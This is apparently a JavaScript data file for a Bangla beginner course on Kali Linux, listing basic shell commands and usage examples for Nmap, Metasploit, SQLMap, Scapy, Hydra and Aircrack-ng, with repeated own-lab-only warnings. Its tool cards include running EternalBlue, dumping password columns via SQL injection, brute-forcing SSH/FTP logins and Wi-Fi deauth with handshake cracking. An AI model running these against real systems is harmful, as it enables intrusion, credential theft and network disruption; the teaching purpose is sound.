// Beginner learning content — Kali Linux basics + important tools.
// All demos are for the user's own lab (localhost / own VM) only.

export const LEARNING_PATH = [
  {
    step: 1,
    title: 'Kali Linux সেটআপ করো',
    text: 'Kali Linux ইনস্টল বা USB থেকে বুট করো, টার্মিনাল খুলতে শেখো। চ্যানেলের Boot Tutorial ভিডিওটা দেখে নাও।',
  },
  {
    step: 2,
    title: 'বেসিক কমান্ড প্র্যাকটিস করো',
    text: 'নিচের কমান্ডগুলো মুখস্থ না করে টার্মিনালে লিখে লিখে প্র্যাকটিস করো — ফাইল বানানো, দেখা, মুছে ফেলা।',
  },
  {
    step: 3,
    title: 'ফাইল সিস্টেম ও পারমিশন বোঝো',
    text: 'Linux-এ ফোল্ডার কাঠামো, chmod / chown আর sudo কীভাবে কাজ করে — এটা না বুঝলে টুল চালানো কঠিন হবে।',
  },
  {
    step: 4,
    title: 'নেটওয়ার্কিং বেসিক শেখো',
    text: 'IP ঠিকানা, পোর্ট, ping — নেটওয়ার্ক কীভাবে কাজ করে বুঝলে স্ক্যানিং আর টেস্টিং সহজ হয়ে যাবে।',
  },
  {
    step: 5,
    title: 'একটা টুল দিয়ে শুরু করো',
    text: 'Nmap দিয়ে শুরু করো — নেটওয়ার্ক স্ক্যান করা শেখো। তারপর Metasploit আর OWASP ZAP-এ যাও।',
  },
  {
    step: 6,
    title: 'নিজের ল্যাবে প্র্যাকটিস করো',
    text: 'সব প্র্যাকটিস নিজের কম্পিউটারে — localhost, নিজের VM বা নিজের টেস্ট সাইটে। অন্যের সিস্টেমে অনুমতি ছাড়া কখনো নয়।',
  },
]

export const COMMAND_GROUPS = [
  {
    id: 'nav',
    title: 'নেভিগেশন — কোথায় আছো, কী আছে',
    commands: [
      { cmd: 'pwd', desc: 'তুমি এখন কোন ফোল্ডারে আছো দেখাবে' },
      { cmd: 'ls', desc: 'এই ফোল্ডারের ফাইল আর ফোল্ডারগুলো দেখাবে' },
      { cmd: 'ls -l', desc: 'ফাইলের বিস্তারিত তথ্য — সাইজ, পারমিশন, তারিখসহ দেখাবে' },
      { cmd: 'ls -la', desc: 'লুকানো (hidden) ফাইলসহ সবকিছু দেখাবে' },
      { cmd: 'cd Documents', desc: 'Documents ফোল্ডারে যাবে' },
      { cmd: 'cd ..', desc: 'এক ধাপ উপরের ফোল্ডারে যাবে' },
      { cmd: 'clear', desc: 'টার্মিনালের স্ক্রিন পরিষ্কার করবে' },
    ],
  },
  {
    id: 'files',
    title: 'ফাইল তৈরি, দেখা ও এডিট',
    commands: [
      { cmd: 'touch note.txt', desc: 'note.txt নামে খালি ফাইল বানাবে' },
      { cmd: 'nano note.txt', desc: 'টার্মিনালের ভেতরেই ফাইলটি খুলে লেখা যাবে (Ctrl+X দিয়ে বের হও)' },
      { cmd: 'cat note.txt', desc: 'ফাইলের ভেতরের লেখা স্ক্রিনে দেখাবে' },
      { cmd: 'mkdir myfolder', desc: 'myfolder নামে নতুন ফোল্ডার বানাবে' },
      { cmd: 'cp note.txt copy.txt', desc: 'note.txt-এর একটা কপি copy.txt নামে বানাবে' },
      { cmd: 'mv note.txt newname.txt', desc: 'ফাইলের নাম বদলাবে (বা অন্য ফোল্ডারে সরাবে)' },
      { cmd: 'rm note.txt', desc: 'ফাইলটি মুছে ফেলবে — সাবধানে, ফিরে পাওয়া যায় না' },
    ],
  },
  {
    id: 'system',
    title: 'নিজের সিস্টেম চেনা',
    commands: [
      { cmd: 'whoami', desc: 'তুমি কোন ইউজার হিসেবে লগইন আছো দেখাবে' },
      { cmd: 'hostname', desc: 'তোমার কম্পিউটারের নাম দেখাবে' },
      { cmd: 'uname -a', desc: 'অপারেটিং সিস্টেম আর কার্নেলের তথ্য দেখাবে' },
      { cmd: 'history', desc: 'তুমি আগে যেসব কমান্ড চালিয়েছো তার তালিকা দেখাবে' },
    ],
  },
  {
    id: 'permission',
    title: 'পারমিশন ও অ্যাডমিন (sudo)',
    commands: [
      { cmd: 'sudo apt update', desc: 'অ্যাডমিন অনুমতি নিয়ে প্যাকেজ তালিকা আপডেট করবে' },
      { cmd: 'chmod +x script.sh', desc: 'script.sh ফাইলটিকে চালানোর (execute) অনুমতি দেবে' },
      { cmd: 'chmod 755 file.txt', desc: 'ফাইলের পারমিশন নম্বর দিয়ে বদলাবে (rwxr-xr-x)' },
      { cmd: 'chown rahad file.txt', desc: 'ফাইলের মালিক বদলে rahad করবে' },
    ],
  },
  {
    id: 'packages',
    title: 'সফটওয়্যার ইনস্টল ও আপডেট',
    commands: [
      { cmd: 'sudo apt update', desc: 'কোন সফটওয়্যারের নতুন ভার্সন আছে তা চেক করবে' },
      { cmd: 'sudo apt upgrade', desc: 'ইনস্টল করা সফটওয়্যারগুলো আপডেট করবে' },
      { cmd: 'sudo apt install nmap', desc: 'nmap টুলটি ইনস্টল করবে' },
    ],
  },
  {
    id: 'search',
    title: 'খোঁজাখুঁজি ও সাহায্য',
    commands: [
      { cmd: 'find /home -name "*.txt"', desc: '/home-এ সব .txt ফাইল খুঁজে বের করবে' },
      { cmd: 'grep "error" log.txt', desc: 'log.txt-এ "error" লেখা লাইনগুলো খুঁজবে' },
      { cmd: 'which nmap', desc: 'nmap কমান্ডটি কোথায় ইনস্টল আছে দেখাবে' },
      { cmd: 'man ls', desc: 'ls কমান্ডের সম্পূর্ণ ম্যানুয়াল/সাহায্য দেখাবে' },
      { cmd: 'echo "Hello World"', desc: 'স্ক্রিনে লেখা ছাপাবে — স্ক্রিপ্টে খুব কাজের' },
    ],
  },
  {
    id: 'network',
    title: 'নেটওয়ার্ক বেসিক',
    commands: [
      { cmd: 'ip a', desc: 'তোমার IP ঠিকানা আর নেটওয়ার্ক ইন্টারফেস দেখাবে' },
      { cmd: 'ping google.com', desc: 'ইন্টারনেট সংযোগ ঠিক আছে কি না চেক করবে (Ctrl+C দিয়ে থামাও)' },
      { cmd: 'hostname -I', desc: 'শুধু তোমার IP ঠিকানাটা দেখাবে' },
      { cmd: 'ifconfig', desc: 'নেটওয়ার্ক ইন্টারফেসের পুরনো স্টাইলের তথ্য দেখাবে' },
    ],
  },
  {
    id: 'monitor',
    title: 'সিস্টেম মনিটর করা',
    commands: [
      { cmd: 'df -h', desc: 'হার্ডডিস্কে কত জায়গা খালি আছে দেখাবে' },
      { cmd: 'free -h', desc: 'RAM কতটুকু ব্যবহার হচ্ছে দেখাবে' },
      { cmd: 'ps aux', desc: 'এখন কোন কোন প্রোগ্রাম চলছে তার তালিকা দেখাবে' },
    ],
  },
]

export const TOOLS = [
  {
    name: 'Nmap',
    img: '/tools/nmap.webp',
    tag: 'Network Scanner',
    desc: 'নেটওয়ার্কে কোন ডিভাইস আছে, কোন পোর্ট খোলা — এটা খুঁজে বের করার সবচেয়ে জনপ্রিয় টুল। শেখার শুরু এখান থেকেই।',
    install: 'sudo apt install nmap',
    commands: [
      { cmd: 'nmap -sn 192.168.1.0/24', desc: 'তোমার Wi-Fi নেটওয়ার্কে কোন কোন ডিভাইস আছে দেখাবে' },
      { cmd: 'nmap -sV 192.168.1.1', desc: 'একটা ডিভাইসের খোলা পোর্ট আর সার্ভিসের ভার্সন দেখাবে' },
      { cmd: 'nmap -A 192.168.1.1', desc: 'OS শনাক্তকরণসহ বিস্তারিত স্ক্যান করবে (সময় বেশি লাগে)' },
    ],
  },
  {
    name: 'Metasploit',
    img: '/tools/metasploit.png',
    tag: 'Exploitation Framework',
    desc: 'দুর্বলতা খুঁজে বের করে টেস্ট করার ফ্রেমওয়ার্ক — শুধু নিজের ল্যাবের দুর্বল VM-এ প্র্যাকটিস করো।',
    install: 'sudo apt install metasploit-framework',
    commands: [
      { cmd: 'msfconsole', desc: 'Metasploit কনসোল চালু করবে' },
      { cmd: 'search smb', desc: 'SMB-সংক্রান্ত এক্সপ্লয়েট খুঁজবে' },
      { cmd: 'use exploit/windows/smb/ms17_010_eternalblue', desc: 'একটি এক্সপ্লয়েট বেছে নেবে' },
      { cmd: 'show options', desc: 'ওই এক্সপ্লয়েটের সেটিংস দেখাবে' },
      { cmd: 'set RHOSTS 192.168.1.10', desc: 'টার্গেট IP সেট করবে (নিজের ল্যাবের IP)' },
      { cmd: 'run', desc: 'এক্সপ্লয়েটটি চালাবে' },
    ],
  },
  {
    name: 'SQLMap',
    img: '/tools/sqlmap.webp',
    tag: 'SQL Injection Testing',
    desc: 'ওয়েবসাইটে SQL Injection দুর্বলতা আছে কি না টেস্ট করার টুল — শুধু নিজের টেস্ট সাইটে (localhost) ব্যবহার করো। নিচের ধাপগুলো একটার পর একটা: প্রথমে দুর্বলতা আছে কি না, তারপর ডাটাবেস → টেবিল → কলাম → ডেটা।',
    install: 'sudo apt install sqlmap',
    commands: [
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" --batch', desc: 'প্রথম ধাপ: প্রশ্ন না করে অটোমেটিক টেস্ট — id প্যারামিটারে SQL Injection আছে কি না বের করবে' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" -p id', desc: 'শুধু নির্দিষ্ট প্যারামিটার (id) টেস্ট করবে, বাকিগুলো বাদ' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" --dbs', desc: 'টেস্ট সাইটের সব ডাটাবেসের নাম বের করবে' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" --current-db --current-user', desc: 'এখন কোন ডাটাবেস আর কোন ডাটাবেস-ইউজার ব্যবহার হচ্ছে দেখাবে' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" --is-dba', desc: 'ডাটাবেস ইউজার অ্যাডমিন (DBA) কি না যাচাই করবে — DBA হলে ঝুঁকি সবচেয়ে বেশি' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" -D mydb --tables', desc: 'mydb ডাটাবেসের ভেতরের টেবিলগুলো দেখাবে' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" -D mydb -T users --columns', desc: 'users টেবিলের কলামগুলো (id, username, password ইত্যাদি) দেখাবে' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" -D mydb -T users -C username,password --dump', desc: 'শুধু username আর password কলামের ডেটা বের করবে — নিজের টেস্ট ডেটাবেসেই করো' },
      { cmd: 'sqlmap -u "http://localhost/login.php" --forms --batch', desc: 'পেজের লগইন/সার্চ ফর্ম নিজে খুঁজে সেগুলো টেস্ট করবে' },
      { cmd: 'sqlmap -r request.txt --batch', desc: 'Burp Suite থেকে সেভ করা রিকোয়েস্ট ফাইল দিয়ে টেস্ট — লগইন করা পেজ টেস্টে কাজের' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" --cookie="PHPSESSID=তোমার_সেশন"', desc: 'লগইন সেশন কুকিসহ টেস্ট করবে, যাতে লগইন-পরবর্তী পেজও টেস্ট হয়' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" --level=3 --risk=2', desc: 'আরও গভীর ও বেশি ধরনের টেস্ট — সময় বেশি লাগে, শুধু নিজের সাইটে' },
      { cmd: 'sqlmap -u "http://localhost/test.php?id=1" --technique=BEUST', desc: 'কোন কৌশলে টেস্ট হবে ঠিক করে দেবে: Boolean, Error, Union, Stacked, Time-based' },
      { cmd: 'sqlmap --wizard', desc: 'বিগিনার মোড — ধাপে ধাপে প্রশ্ন করে নিজেই কমান্ড সাজিয়ে নেবে' },
      { cmd: 'sqlmap -h', desc: 'সব অপশনের সাহায্য (help) দেখাবে' },
    ],
  },
  {
    name: 'Scapy',
    img: '/tools/scapy.png',
    tag: 'Packet Crafting & Network Analysis',
    desc: 'Scapy হলো Python দিয়ে তৈরি নেটওয়ার্ক টুল — নিজে হাতে নেটওয়ার্ক প্যাকেট বানানো, পাঠানো, ধরা (sniff) আর বিশ্লেষণ করা যায়। Wireshark যেখানে শুধু প্যাকেট দেখে, Scapy সেখানে প্যাকেট তৈরি করতেও পারে — তাই এটি শক্তিশালী, আবার বিপজ্জনকও: ভুল বা খারাপ উদ্দেশ্যে ব্যবহারে নেটওয়ার্কে ভুয়া (spoofed) প্যাকেট পাঠানো, অন্যের ট্রাফিক শোনা, এমনকি সার্ভিস ব্যাহত করা সম্ভব। সেজন্য শুধু নিজের ল্যাব নেটওয়ার্কে (নিজের রাউটার/VM) প্র্যাকটিস করো, অন্যের নেটওয়ার্কে কখনো নয়।',
    install: 'sudo apt install python3-scapy',
    commands: [
      { cmd: 'sudo scapy', desc: 'Scapy-র ইন্টার‌্যাক্টিভ কনসোল চালু করবে (প্যাকেট পাঠাতে sudo লাগে)' },
      { cmd: 'ls()', desc: 'Scapy-তে কোন কোন প্রোটোকল (IP, TCP, UDP, ICMP…) আছে তার তালিকা দেখাবে' },
      { cmd: 'IP()', desc: 'একটি IP প্যাকেট বানাবে — ডিফল্ট মানগুলো দেখে বোঝো প্যাকেটের গঠন' },
      { cmd: 'IP(dst="192.168.1.1")/ICMP()', desc: 'নিজের রাউটারের দিকে একটি ping (ICMP) প্যাকেট সাজাবে' },
      { cmd: 'sr1(IP(dst="192.168.1.1")/ICMP())', desc: 'প্যাকেটটি পাঠিয়ে উত্তরের অপেক্ষা করবে — রাউটার সাড়া দিলে reply দেখাবে' },
      { cmd: 'pkt = IP(dst="192.168.1.1")/TCP(dport=80, flags="S")', desc: 'TCP SYN প্যাকেট বানাবে — পোর্ট স্ক্যানিংয়ের ভিত্তি এটাই' },
      { cmd: 'pkt.show()', desc: 'বানানো প্যাকেটের প্রতিটা ফিল্ড বিস্তারিত দেখাবে' },
      { cmd: 'sniff(count=10)', desc: 'নিজের নেটওয়ার্ক ইন্টারফেসে আসা প্রথম ১০টি প্যাকেট ধরবে' },
      { cmd: 'sniff(filter="icmp", count=5)', desc: 'শুধু ICMP (ping) প্যাকেট ফিল্টার করে ধরবে' },
      { cmd: 'arping("192.168.1.0/24")', desc: 'নিজের Wi-Fi নেটওয়ার্কে কোন ডিভাইস আছে ARP দিয়ে খুঁজবে' },
      { cmd: 'wrpcap("capture.pcap", packets)', desc: 'ধরা প্যাকেটগুলো .pcap ফাইলে সেভ করবে — পরে Wireshark-এ খোলা যাবে' },
      { cmd: 'rdpcap("capture.pcap")', desc: 'সেভ করা .pcap ফাইল পড়ে প্যাকেটগুলো আবার বিশ্লেষণ করবে' },
    ],
  },
  {
    name: 'OWASP ZAP',
    img: '/tools/zap.png',
    tag: 'Web Vulnerability Scanner',
    desc: 'ওয়েবসাইটের নিরাপত্তা দুর্বলতা স্ক্যান করার ফ্রি টুল — নিজের লোকাল সাইট স্ক্যান করে শেখো।',
    install: 'sudo apt install zaproxy',
    commands: [
      { cmd: 'zaproxy', desc: 'ZAP চালু করবে (গ্রাফিক্যাল ইন্টারফেস আসবে)' },
      { cmd: 'Quick Start → Automated Scan', desc: 'তোমার টেস্ট সাইটের URL দিয়ে অটো স্ক্যান চালাও' },
      { cmd: 'Alerts ট্যাব', desc: 'স্ক্যান শেষে পাওয়া দুর্বলতাগুলো এখানে দেখাবে' },
    ],
  },
  {
    name: 'Burp Suite',
    img: '/tools/burp.webp',
    tag: 'Web Proxy & Testing',
    desc: 'ব্রাউজার আর ওয়েবসাইটের মাঝখানে বসে রিকোয়েস্ট দেখা আর বদলানোর টুল — ওয়েব হ্যাকিং শেখার মূল হাতিয়ার।',
    install: 'sudo apt install burpsuite',
    commands: [
      { cmd: 'burpsuite', desc: 'Burp Suite চালু করবে' },
      { cmd: 'Proxy → Intercept on', desc: 'ব্রাউজারের রিকোয়েস্ট আটকে দেখতে পারবে' },
      { cmd: 'Target → Site map', desc: 'ঘুরে দেখা সাইটের পেজগুলোর ম্যাপ বানাবে' },
    ],
  },
  {
    name: 'Wireshark',
    img: '/tools/wireshark.png',
    tag: 'Network Analyzer',
    desc: 'নেটওয়ার্ক দিয়ে কী ডেটা যাচ্ছে তা ধরে বিশ্লেষণ করার টুল — প্যাকেট কীভাবে কাজ করে বুঝতে সেরা।',
    install: 'sudo apt install wireshark',
    commands: [
      { cmd: 'sudo wireshark', desc: 'Wireshark চালু করবে, ইন্টারফেস বেছে নাও' },
      { cmd: 'http', desc: 'ফিল্টারে লিখলে শুধু HTTP প্যাকেট দেখাবে' },
      { cmd: 'ip.addr == 192.168.1.1', desc: 'একটি নির্দিষ্ট IP-এর প্যাকেট ফিল্টার করবে' },
    ],
  },
  {
    name: 'Hydra',
    img: '/tools/hydra.jpg',
    tag: 'Login Testing',
    desc: 'লগইন পেজে দুর্বল পাসওয়ার্ড টেস্ট করার টুল — শুধু নিজের ল্যাবের সার্ভারে, নিজের অ্যাকাউন্টে ব্যবহার করো।',
    install: 'sudo apt install hydra',
    commands: [
      { cmd: 'hydra -l admin -P passwords.txt ssh://192.168.1.10', desc: 'নিজের ল্যাবের SSH সার্ভারে পাসওয়ার্ড লিস্ট টেস্ট করবে' },
      { cmd: 'hydra -L users.txt -P passwords.txt ftp://192.168.1.10', desc: 'ইউজার আর পাসওয়ার্ড লিস্ট দিয়ে FTP টেস্ট করবে' },
    ],
  },
  {
    name: 'Aircrack-ng',
    img: '/tools/aircrack.webp',
    tag: 'WiFi Security Testing',
    desc: 'Kali-র Wi-Fi টেস্টিং স্যুট — একটা টুল না, কয়েকটা টুলের পরিবার: airmon-ng (মনিটর মোড), airodump-ng (নেটওয়ার্ক দেখা ও প্যাকেট ধরা), aireplay-ng (প্যাকেট পাঠানো), aircrack-ng (ধরা হ্যান্ডশেক থেকে নিজের পাসওয়ার্ডের শক্তি যাচাই)। এটা দিয়ে বোঝা যায় তোমার Wi-Fi পাসওয়ার্ড কতটা শক্তিশালী, কোন এনক্রিপশন (WEP/WPA/WPA2) চলছে, আর কারা তোমার নেটওয়ার্কে যুক্ত আছে। দুর্বল পাসওয়ার্ড হলে হ্যান্ডশেক ধরে অফলাইনে ভাঙা সম্ভব — তাই শক্তিশালী পাসওয়ার্ড আর WPA2/WPA3 জরুরি। শুধু নিজের Wi-Fi-তে টেস্ট করো, অন্যের Wi-Fi-তে কখনো নয়।',
    install: 'sudo apt install aircrack-ng',
    commands: [
      { cmd: 'iwconfig', desc: 'তোমার Wi-Fi কার্ডের নাম (wlan0) আর অবস্থা দেখাবে — প্রথম ধাপ' },
      { cmd: 'sudo airmon-ng check kill', desc: 'মনিটর মোডে বাধা দেওয়া প্রসেসগুলো বন্ধ করবে' },
      { cmd: 'sudo airmon-ng start wlan0', desc: 'Wi-Fi কার্ডকে মনিটর মোডে নেবে (নাম হবে wlan0mon)' },
      { cmd: 'sudo airodump-ng wlan0mon', desc: 'আশেপাশের Wi-Fi নেটওয়ার্ক, চ্যানেল, এনক্রিপশন আর সিগন্যাল দেখাবে (Ctrl+C দিয়ে থামাও)' },
      { cmd: 'sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w mywifi wlan0mon', desc: 'শুধু নিজের রাউটারের (BSSID) প্যাকেট ধরে mywifi ফাইলে সেভ করবে — চ্যানেল নম্বর নিজেরটা দাও' },
      { cmd: 'sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF wlan0mon', desc: 'নিজের রাউটারে deauth প্যাকেট পাঠিয়ে হ্যান্ডশেক ধরার সুযোগ বানাবে — শুধু নিজের নেটওয়ার্কে, অন্যেরটায় এটা আক্রমণ' },
      { cmd: 'aircrack-ng mywifi-01.cap', desc: 'ধরা ফাইলে হ্যান্ডশেক আছে কি না যাচাই করবে' },
      { cmd: 'aircrack-ng -w /usr/share/wordlists/rockyou.txt mywifi-01.cap', desc: 'ওয়ার্ডলিস্ট দিয়ে নিজের পাসওয়ার্ড ভাঙা যায় কি না টেস্ট — ভাঙলে বুঝবে পাসওয়ার্ড বদলাতে হবে' },
      { cmd: 'sudo airmon-ng stop wlan0mon', desc: 'মনিটর মোড বন্ধ করে স্বাভাবিক অবস্থায় ফেরাবে' },
      { cmd: 'sudo systemctl restart NetworkManager', desc: 'Wi-Fi আবার স্বাভাবিকভাবে চালু করবে' },
    ],
  },
]

export const KALI_CLASS_VIDEO = {
  id: 'qC54vxV8CrI',
  title: 'Kali Linux Zero to Hero Class 01 — Basic Commands Tutorial in Bangla',
}
